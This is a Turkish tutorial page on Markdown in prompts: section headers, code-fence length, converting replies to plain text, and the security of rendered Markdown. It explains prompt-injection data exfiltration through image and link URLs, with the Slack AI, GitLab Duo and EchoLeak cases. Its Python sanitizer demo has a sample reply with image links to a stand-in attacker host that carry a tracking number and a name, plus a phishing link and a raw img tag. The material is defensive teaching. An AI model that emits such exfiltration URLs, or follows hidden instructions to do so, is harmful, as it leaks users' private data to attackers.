---
title: Markdown prompt'u (Markdown Prompting)
description: Prompt'u Markdown başlıkları, listeleri ve kod bloklarıyla yazmak, veride ters tırnak varken kod bloğu çitinin uzunluğunu seçmek, cevabın Markdown olup olmayacağını yönlendirmek, Markdown cevabını düz metne çevirmek, render edilen Markdown'ın güvenlik riskleri, görsellerle veri sızdırma ve Python ile görsel ve bağlantıları izin listesine göre temizlemek.
---

# Markdown prompt'u (Markdown Prompting)

Markdown, `## Başlık`, `- madde` ve `**kalın**` gibi birkaç basit işaretle düz metne yapı kazandıran bir yazım biçimidir. Modeller hem prompt'taki Markdown'ı iyi anlar, hem de sohbet arayüzlerinde cevaplarını büyük ölçüde Markdown'la yazar. Markdown prompt'u (**Markdown prompting**), prompt'u Markdown ile düzenlemek ve modelin Markdown cevabını gideceği yere uygun, güvenli bir biçimde kullanmaktır. Bu sayfada iki tarafı da göreceksiniz: Markdown'ı prompt'ta bir yapı aracı olarak kullanmak ve Markdown çıktısının taşıdığı riskleri yönetmek.

::: info Bu konuda
- Prompt'ta Markdown: başlıklar, listeler ve kod blokları
- Veride ters tırnak varken kod bloğunu doğru açıp kapatmak
- Cevap Markdown mı olsun, düz metin mi?
- Markdown cevabını düz metne çevirmek
- Render edilen Markdown neden bir güvenlik konusudur?
- Görsellerle veri sızdırma ve gerçek olaylar
- Python ile görsel ve bağlantıları izin listesine göre temizlemek
:::

## Prompt'ta Markdown

OpenAI'nin GPT-4.1 prompt rehberi (Nisan 2025), prompt'ta ayraç seçerken Markdown'la başlamayı önerir: ana bölümler ve alt bölümler için Markdown başlıkları (gerekirse dördüncü seviyeye kadar), kodu kesin olarak sarmak için satır içi ters tırnak ya da kod blokları, gerektiğinde numaralı ya da madde işaretli listeler. Rehber artık arşivlenmiş durumdadır, ama önerisi Markdown'ın neden bu kadar yaygın olduğunu iyi özetler: hem insan hem model için okunur, ek bir kaçış kuralı istemez.

Markdown ile yazılmış bir sistem prompt'u şöyle görünebilir:

````markdown
# Rol ve amaç
Bir kargo şirketinin müşteri asistanısın. Gönderi durumu sorularını cevaplarsın.

# Talimatlar
- Yalnızca aşağıdaki "Gönderi kaydı" bölümündeki bilgileri kullan.
- Kayıtta olmayan bir bilgi sorulursa, bilmediğini söyle.

## Ton
- Kısa ve nazik ol. En fazla üç cümle yaz.

# Çıktı biçimi
Düz metin yaz. Başlık, liste ve kalın yazı kullanma.

# Gönderi kaydı
```text
takip_no: TR-1042
durum: dağıtımda
tahmini_teslim: 2026-11-29
```
````

Bu örnekteki seçimlere bakalım. Bölümler `#` ile, bir alt bölüm `##` ile açıldı; bu, hangi kuralın hangi başlığa ait olduğunu gösterir. Kurallar madde işaretleriyle yazıldı; her madde tek bir kural. Gönderi kaydı bir kod bloğunun içine kondu; bu, kaydın talimat değil veri olduğunu ve tam olarak bu karakterlerden oluştuğunu gösterir. Bölümleri adlandırmanın ve sıralamanın pratiği [Yapılandırılmış prompt](./structured-prompting), başlık ve boşlukla okunurluk da [Prompt biçimlendirme](./prompt-formatting) konusunda anlatılıyor.

::: warning Markdown verisini Markdown başlıklarıyla ayırmayın
İşlediğiniz veri kendisi Markdown ise (bir README dosyası, bir wiki sayfası, başka bir modelin cevabı), prompt'unuzun `#` başlıkları verinin başlıklarıyla karışır. Model, verideki `# Talimatlar` başlığını sizin bölümünüz sanabilir. Bu durumda veriyi bir kod bloğuna ya da XML etiketlerine koyun. Etiketlerle ayırma [XML prompt'u](./xml-prompting) konusunda.
:::

## Kod bloğunun çiti

Yukarıdaki örneğin kendisi bir sorunu gösteriyor: prompt'un içinde üç ters tırnaklı bir kod bloğu vardı, bu yüzden bütün prompt'u bu sayfada göstermek için **dört** ters tırnak kullanmak gerekti. Kod bloğunu açan ve kapatan ters tırnak dizisine çit (**fence**) denir. CommonMark belirtimine (0.31.2, 2024) göre bir çit en az üç ters tırnaktan oluşur ve blok, açılış çitiyle aynı karakteri **en az onun kadar** tekrarlayan bir kapanış çitiyle biter.

Bu kural prompt üretirken önemlidir. Bir belgeyi üç ters tırnaklı bir bloğa koyarsanız ve belgenin içinde de üç ters tırnak varsa, blok belgenin ortasında kapanır. Belgenin geri kalanı blok dışına taşar ve modele talimat gibi görünebilir. Çözüm, çiti verideki en uzun ters tırnak dizisinden bir fazla uzunlukta seçmektir:

```python
import re


def kod_blogu(icerik, dil=""):
    en_uzun = max((len(m) for m in re.findall(r"`+", icerik)), default=0)
    cit = "`" * max(3, en_uzun + 1)
    return f"{cit}{dil}\n{icerik}\n{cit}"


belge = "Kurulum:\n```bash\nnpm install\n```\nSonra sunucuyu başlatın."
print(kod_blogu(belge, "markdown"))
```

`````text
````markdown
Kurulum:
```bash
npm install
```
Sonra sunucuyu başlatın.
````
`````

`` re.findall(r"`+", icerik) `` metindeki her ardışık ters tırnak dizisini bulur, `max` en uzununun uzunluğunu alır. Belgede üç ters tırnak olduğu için çit dört ters tırnak oldu. Hiç ters tırnak olmayan bir metinde `default=0` sayesinde çit üç ters tırnak olur. Böylece içerik ne olursa olsun, blok yalnızca sizin kapattığınız yerde kapanır.

::: tip Akılda tutun
Veriyi bir kod bloğuna koyarken çiti, verideki en uzun ters tırnak dizisinden uzun seçin. Aksi halde blok verinin ortasında kapanır.
:::

## Cevap Markdown mı olsun?

Sohbet için eğitilmiş modeller, cevaplarında varsayılan olarak bolca Markdown kullanır: başlıklar, madde işaretleri, kalın yazı. Bu, cevabı bir sohbet arayüzü gösterecekse iyidir. Ama cevap bir SMS'e, bir sesli asistana, düz metin bir e-postaya ya da bir veritabanı alanına gidiyorsa, `**` ve `##` işaretleri okuyucuya gürültü olarak ulaşır.

Anthropic'in prompt yazma rehberi (2026) bu konuda üç pratik öneri verir:

1. **Ne yapılmayacağını değil, ne yapılacağını söyleyin.** "Cevabında Markdown kullanma" yerine "Cevabın akıcı paragraflardan oluşsun" yazın.
2. **Prompt'unuzun biçimini istediğiniz çıktıya yaklaştırın.** Prompt'taki biçim cevabın biçimini etkileyebilir; prompt'tan Markdown'ı çıkarmak cevaptaki Markdown miktarını azaltabilir.
3. **Biçim tercihini ayrıntılı yazın.** Rehber, raporlarda ve uzun metinlerde paragraf kullanmayı, Markdown'ı satır içi kod, kod blokları ve basit başlıklarla sınırlamayı ve listeleri yalnızca gerçekten ayrık maddeler için kullanmayı anlatan uzun bir örnek talimat verir.

Bu öneriler, yukarıdaki sistem prompt'undaki "Çıktı biçimi" bölümünün neden "Düz metin yaz" ile başladığını da açıklar. Çıktı biçimini tanımlamanın genel pratiği [Çıktı biçimlendirme](./output-formatting) konusunda anlatılıyor.

::: warning Talimat her zaman yetmez
En açık talimata rağmen model arada bir kalın yazı ya da liste kullanabilir. Cevap Markdown'ın hiç işlemediği bir kanala gidiyorsa, talimatın yanına bir de kod tarafında düz metne çevirme adımı koyun.
:::

## Markdown cevabını düz metne çevirmek

Aşağıdaki fonksiyon, sık görülen Markdown işaretlerini düz metne çevirir: başlık işaretlerini siler, kalın ve italik işaretlerini kaldırır, bağlantıları "metin (adres)" biçimine çevirir, görselleri atar ve madde işaretlerini `•` karakterine dönüştürür. Gerçek bir Markdown ayrıştırıcısı değildir; sık görülen durumlar için kurallar listesidir:

```python
import re

KURALLAR = [
    (re.compile(r"^```[^\n]*\n(.*?)^```\s*$", re.DOTALL | re.MULTILINE), r"\1"),
    (re.compile(r"!\[([^\]]*)\]\([^)]*\)"), ""),
    (re.compile(r"\[([^\]]+)\]\(([^)\s]+)[^)]*\)"), r"\1 (\2)"),
    (re.compile(r"^#{1,6}\s+", re.MULTILINE), ""),
    (re.compile(r"(\*\*|__)(.+?)\1"), r"\2"),
    (re.compile(r"(?<![\w*])\*(?!\s)(.+?)(?<!\s)\*(?![\w*])"), r"\1"),
    (re.compile(r"`([^`]+)`"), r"\1"),
    (re.compile(r"^[ \t]*[-*+][ \t]+", re.MULTILINE), "• "),
]


def duz_metne(markdown):
    metin = markdown
    for kalip, yerine in KURALLAR:
        metin = kalip.sub(yerine, metin)
    return re.sub(r"\n{3,}", "\n\n", metin).strip()


cevap = """## Kargo durumu
Siparişiniz **yolda**, tahmini teslim *yarın*.

- Takip no: `TR-1042`
- [Takip sayfası](https://kargo.example.com/t/TR-1042)

Puan: 2 * 3 = 6 değil, 5 * 2 = 10"""
print(duz_metne(cevap))
```

```text
Kargo durumu
Siparişiniz yolda, tahmini teslim yarın.

• Takip no: TR-1042
• Takip sayfası (https://kargo.example.com/t/TR-1042)

Puan: 2 * 3 = 6 değil, 5 * 2 = 10
```

Kuralların sırası önemlidir. Kod blokları önce işlenir, çünkü bloğun içindeki yıldızlar ve diyezler biçim değil, koddur. Görseller bağlantılardan önce işlenir, çünkü görsel yazımı (`![...](...)`) bir bağlantı yazımını içerir; sıra ters olsaydı görselin içi bir bağlantıya dönüşürdü. Kalın yazı (`**`) italikten (`*`) önce işlenir, aksi halde italik kuralı çift yıldızların yarısını yerdi.

Son satır italik kuralının neden bu kadar karmaşık olduğunu gösteriyor. `2 * 3 = 6 değil, 5 * 2 = 10` satırında iki yıldız var, ama ikisi de çarpma işaretidir. Kuraldaki `(?!\s)` ve `(?<!\s)` ifadeleri, yıldızın hemen ardında ve önünde boşluk olmamasını şart koşar. Markdown'da italik de böyle yazılır: `*yarın*`. Bu yüzden çarpma işaretleri olduğu gibi kaldı. Dar ve iyi test edilmiş kurallar, genel ama kaba kurallardan daha az sürpriz çıkarır.

::: tip Akılda tutun
Cevabın gideceği kanal Markdown göstermiyorsa hem prompt'ta düz metin isteyin hem de kodda düz metne çevirin. Talimat çoğu durumu, kod kalan durumları yakalar.
:::

## Render edilen Markdown bir güvenlik konusudur

Bir sohbet arayüzü modelin Markdown cevabını ekranda gösterirken onu HTML'e çevirir. Bu işleme render etmek denir. Render edilen Markdown'ın iki öğesi ağ isteği yaratır: görseller ve bağlantılar. Bir görsel (`![açıklama](adres)`) ekranda gösterilmek için **otomatik olarak** indirilir; kullanıcının tıklaması gerekmez. Bir bağlantı ise tıklandığında adrese gider.

Model cevabını işlediği metinlerden etkilenerek yazabildiği için, bu iki öğe bir saldırganın elinde veri sızdırma aracına dönüşebilir. Bir belgeye gizlenmiş talimat, modelin adresine konuşmadaki gizli bilgiyi eklediği bir görsel yazmasına yol açar; arayüz görseli göstermeye çalışırken tarayıcı bu adrese istek gönderir ve bilgi saldırganın sunucusuna ulaşır. Saldırının adım adım anlatımı ve Google Bard (2023) ile Microsoft 365 Copilot "EchoLeak" (2025, CVE-2025-32711) olayları [İstem enjeksiyonu](./prompt-injection) konusunda, gizli bilgilerin sızması da [Prompt sızıntısı](./prompt-leakage) konusunda anlatılıyor.

Bu sayfa için önemli olan, bu olaylardan çıkan biçim dersidir. Simon Willison'ın derlediği olay listesinde aynı kalıp farklı yazımlarla tekrar tekrar görülür:

- **Slack AI (Ağustos 2024):** PromptArmor araştırmacıları, zehirlenmiş içeriğin Slack AI'ın, sorgu dizesinde özel veri taşıyan bir **bağlantı** göstermesini sağlayabildiğini gösterdi. Burada görsel değil, tıklanacak bir bağlantı kullanıldı.
- **GitLab Duo (Mayıs 2025):** Gizli bir talimat, Duo'nun özel bir birleştirme isteğinin içeriğini base64 ile kodlayıp bir **HTML görsel etiketi** üzerinden göndermesine yol açtı. GitLab, yalnızca güvenilir alan adlarına başvurulabilmesi için göreli adreslerin içine gömülü adresleri de denetleyen bir kontrol ekledi.
- **EchoLeak (Haziran 2025):** Copilot'un süzgeci satır içi bağlantıları yakalıyor, ama **referans biçimindeki** bağlantıları ve görselleri kaçırıyordu.

Ortak ders şudur: yalnızca en yaygın yazımı süzmek yetmez. Markdown'da bir görseli ya da bağlantıyı yazmanın birden fazla yolu vardır ve saldırganlar süzgecin kaçırdığı yazımı bulur.

<PeMarkdownLeakSyntaxesDiagram />

::: danger Görselleri ve bağlantıları varsayılan olarak güvenilmez sayın
Modelin cevabındaki her görsel adresi, kullanıcı hiçbir şey yapmadan bir ağ isteğine dönüşebilir. Görselleri yalnızca güvendiğiniz alan adlarından gösterin ya da hiç göstermeyin. Bağlantıları da bir izin listesiyle denetleyin; listede olmayan bağlantıları tıklanamaz düz metne çevirin. Satır içi yazımın yanında referans biçimini (`![metin][1]` ve `[1]: adres`) de ele alın.
:::

::: danger Ham HTML'i kapatın
CommonMark, Markdown'ın içinde ham HTML'e izin verir. Modelin cevabındaki bir `<img>` ya da `<script>` etiketi, render ayarlarınıza göre doğrudan sayfanıza girebilir. OWASP'ın 2025 tarihli LLM uygulamaları için ilk 10 risk listesindeki "Improper Output Handling" (LLM05:2025) maddesi, LLM'in ürettiği JavaScript ya da Markdown'ın kullanıcıya döndürülüp tarayıcıda yorumlanmasını siteler arası betik çalıştırmanın (**XSS**) bir örneği olarak sayar. OWASP, modele her kullanıcıya olduğu gibi sıfır güvenle yaklaşmayı, çıktıyı gideceği bağlama göre kodlamayı ve katı bir içerik güvenliği politikası (**Content Security Policy**, CSP) uygulamayı önerir. Markdown render kütüphanenizde ham HTML'i kapatın ve cevabı ekrana koymadan önce temizleyin.
:::

## Python ile görsel ve bağlantıları temizlemek

[İstem enjeksiyonu](./prompt-injection) konusundaki süzgeç yalnızca satır içi görselleri ele alır. Aşağıdaki fonksiyon, yukarıdaki olaylardaki öteki yazımları da kapsayacak biçimde genişletilmiş bir sürümdür ve modelin Markdown cevabını bir sohbet arayüzüne göndermeden önce temizler. Kurallar şunlardır: ham HTML etiketlerinin açılış işareti `&lt;` yazımına çevrilir, izin listesindeki alan adlarına `https` ile giden görseller ve bağlantılar kalır, öteki görseller kaldırılır, öteki bağlantılar düz metne çevrilir. Referans biçimindeki görseller ve tanımlar da ele alınır. Cevap bir modelden gelmiyor; saldırının farklı yazımlarını göstermek için elle yazıldı:

```python
import re
from urllib.parse import urlsplit

IZINLI_ALANLAR = {"kargo.example.com"}

gorsel = re.compile(r"!\[([^\]]*)\]\(\s*([^)\s]+)(?:\s+\"[^\"]*\")?\s*\)")
baglanti = re.compile(r"\[([^\]]*)\]\(\s*([^)\s]+)(?:\s+\"[^\"]*\")?\s*\)")
referans_gorsel = re.compile(r"!\[([^\]]*)\]\[[^\]]*\]")
referans_tanimi = re.compile(r"^ {0,3}\[[^\]]+\]:\s*(\S+).*$", re.MULTILINE)


def izinli_mi(url):
    parca = urlsplit(url)
    return parca.scheme == "https" and parca.hostname in IZINLI_ALANLAR


def markdown_temizle(metin):
    metin = metin.replace("<", "&lt;")
    metin = gorsel.sub(lambda m: m.group(0) if izinli_mi(m.group(2)) else f"[görsel kaldırıldı: {m.group(1)}]", metin)
    metin = referans_gorsel.sub(lambda m: f"[görsel kaldırıldı: {m.group(1)}]", metin)
    metin = baglanti.sub(lambda m: m.group(0) if izinli_mi(m.group(2)) else f"{m.group(1)} (bağlantı kaldırıldı)", metin)
    metin = referans_tanimi.sub(lambda m: m.group(0) if izinli_mi(m.group(1)) else "", metin)
    return metin.strip()


cevap = """## Sipariş durumu
Siparişiniz **kargoda**. [Takip sayfası](https://kargo.example.com/takip?no=TR-1042)
![durum](https://saldirgan.example.net/p.png?v=TR-1042%20Ayse%20Yilmaz)
[Hesabınızı doğrulayın](https://saldirgan.example.net/giris)
![logo][1]
<img src="https://saldirgan.example.net/x.png">

[1]: https://saldirgan.example.net/r.png?v=TR-1042"""
print(markdown_temizle(cevap))
```

```text
## Sipariş durumu
Siparişiniz **kargoda**. [Takip sayfası](https://kargo.example.com/takip?no=TR-1042)
[görsel kaldırıldı: durum]
Hesabınızı doğrulayın (bağlantı kaldırıldı)
[görsel kaldırıldı: logo]
&lt;img src="https://saldirgan.example.net/x.png">
```

Çıktıyı satır satır okuyalım:

1. Başlık ve kalın yazı olduğu gibi kaldı; bunlar ağ isteği yaratmaz.
2. Takip sayfası bağlantısı kaldı, çünkü `kargo.example.com` izin listesinde ve adres `https` ile başlıyor.
3. Saldırganın görseli kaldırıldı. Adresin sonundaki `v=TR-1042%20Ayse%20Yilmaz`, sızdırılmak istenen bilgiydi; `%20` bir boşluğun adres içindeki yazımıdır.
4. "Hesabınızı doğrulayın" bağlantısı tıklanamaz düz metne çevrildi. Bu, oltalama (**phishing**) amaçlı bağlantılara karşı da korur.
5. Referans biçimindeki görsel (`![logo][1]`) kaldırıldı ve adresini tanımlayan `[1]: ...` satırı silindi. EchoLeak olayında atlanan yazım buydu.
6. Ham `<img>` etiketi `&lt;img` olarak yazıldı; tarayıcı onu bir etiket değil metin olarak gösterir.

`izinli_mi` fonksiyonu adresi `urlsplit` ile parçalarına ayırır ve hem şemayı (`https`) hem de alan adını tam eşleşmeyle denetler. Alan adını metin araması ile denetlemek (`"kargo.example.com" in url`) tehlikelidir: `https://saldirgan.example.net/?kargo.example.com` adresi de bu aramadan geçer. Göreli adresler (`/p.png` gibi) alan adı içermediği için reddedilir; GitLab'in eklediği denetim de göreli adreslerin içine gömülü adresleri hedef alıyordu.

::: warning Bu fonksiyon bir başlangıçtır, bütün çözüm değil
Düzenli ifadelerle Markdown temizlemek, Markdown'ın bütün yazım biçimlerini kapsayamaz. Örneğin bazı arayüzler düz metin içindeki çıplak adresleri de kendiliğinden bağlantıya çevirir; bu fonksiyon onlara dokunmaz. Gerçek bir uygulamada temizliği render katmanında yapın: Markdown kütüphanenizde ham HTML'i kapatın, görsel ve bağlantı adreslerini render sırasında izin listesiyle denetleyin ve sayfanıza katı bir içerik güvenliği politikası koyun. Kod tarafındaki temizlik bu katmanların yerine değil, yanına konmalıdır.
:::

<PeMarkdownChannelsDiagram />

::: tip Akılda tutun
Markdown cevabını gideceği kanala göre işleyin: sohbet arayüzünde görselleri ve bağlantıları izin listesine bağlayın ve ham HTML'i kapatın, düz metin kanallarında Markdown'ı düz metne çevirin.
:::

## Terimler

| Türkçe | İngilizce | Açıklama |
| --- | --- | --- |
| Markdown prompt'u | Markdown prompting | Prompt'u Markdown ile düzenlemek ve Markdown cevabını güvenle kullanmak. |
| Çit | Fence | Bir kod bloğunu açan ve kapatan ters tırnak ya da tilde dizisi. |
| Render etmek | Rendering | Markdown'ı ekranda gösterilecek biçime, genellikle HTML'e çevirmek. |
| Veri sızdırma | Data exfiltration | Gizli bilginin yetkisiz bir dış hedefe taşınması. |
| İzin listesi | Allowlist | Yalnızca açıkça izin verilen değerlerin (burada alan adlarının) kabul edildiği liste. |
| Siteler arası betik çalıştırma | Cross-site scripting (XSS) | Bir sayfaya dışarıdan betik sokulup kullanıcının tarayıcısında çalıştırılması. |
| İçerik güvenliği politikası | Content Security Policy (CSP) | Bir sayfanın hangi kaynaklardan görsel, betik ve bağlantı yükleyebileceğini sınırlayan tarayıcı kuralı. |
| Oltalama | Phishing | Kullanıcıyı sahte bir sayfaya yönlendirip bilgi çalmaya çalışmak. |

## Özet

::: tip Özet
- Markdown, prompt'ta bölümleri, kuralları ve verileri ayırmanın en okunur yoludur. OpenAI'nin GPT-4.1 rehberi (2025) ayraç seçiminde Markdown'la başlamayı önerir.
- Veriyi kod bloğuna koyarken çiti verideki en uzun ters tırnak dizisinden uzun seçin. CommonMark'a göre blok, en az açılış çiti kadar uzun bir çitle kapanır.
- Cevabın Markdown olup olmayacağını kanal belirler. Anthropic belgeleri (2026) ne yapılacağını söylemeyi ve prompt'un biçimini istenen çıktıya yaklaştırmayı önerir. Düz metin kanallarında kod tarafında da düz metne çevirin.
- Render edilen Markdown'daki görseller kullanıcı tıklamadan ağ isteği yapar. Gizli bir talimat, modelin görsel adresine veri eklemesine ve bu verinin sızmasına yol açabilir; Slack AI (2024), GitLab Duo (2025) ve EchoLeak (2025) bunun örnekleridir.
- Görselleri ve bağlantıları alan adı izin listesine bağlayın, referans biçimini de ele alın, ham HTML'i kapatın ve katı bir içerik güvenliği politikası kullanın.
:::

## Kaynaklar

- [OpenAI Cookbook: GPT-4.1 Prompting Guide (Nisan 2025, arşivlenmiş)](https://developers.openai.com/cookbook/examples/gpt4-1_prompting_guide)
- [Anthropic belgeleri: Prompting best practices (çıktı biçimi)](https://platform.claude.com/docs/en/build-with-claude/prompt-engineering/claude-prompting-best-practices)
- [CommonMark Spec 0.31.2: Fenced code blocks](https://spec.commonmark.org/0.31.2/#fenced-code-blocks)
- [Simon Willison: markdown-exfiltration etiketi](https://simonwillison.net/tags/markdown-exfiltration/)
- [OWASP GenAI: LLM05:2025 Improper Output Handling](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)
- [Python belgeleri: urllib.parse.urlsplit](https://docs.python.org/3/library/urllib.parse.html#urllib.parse.urlsplit)
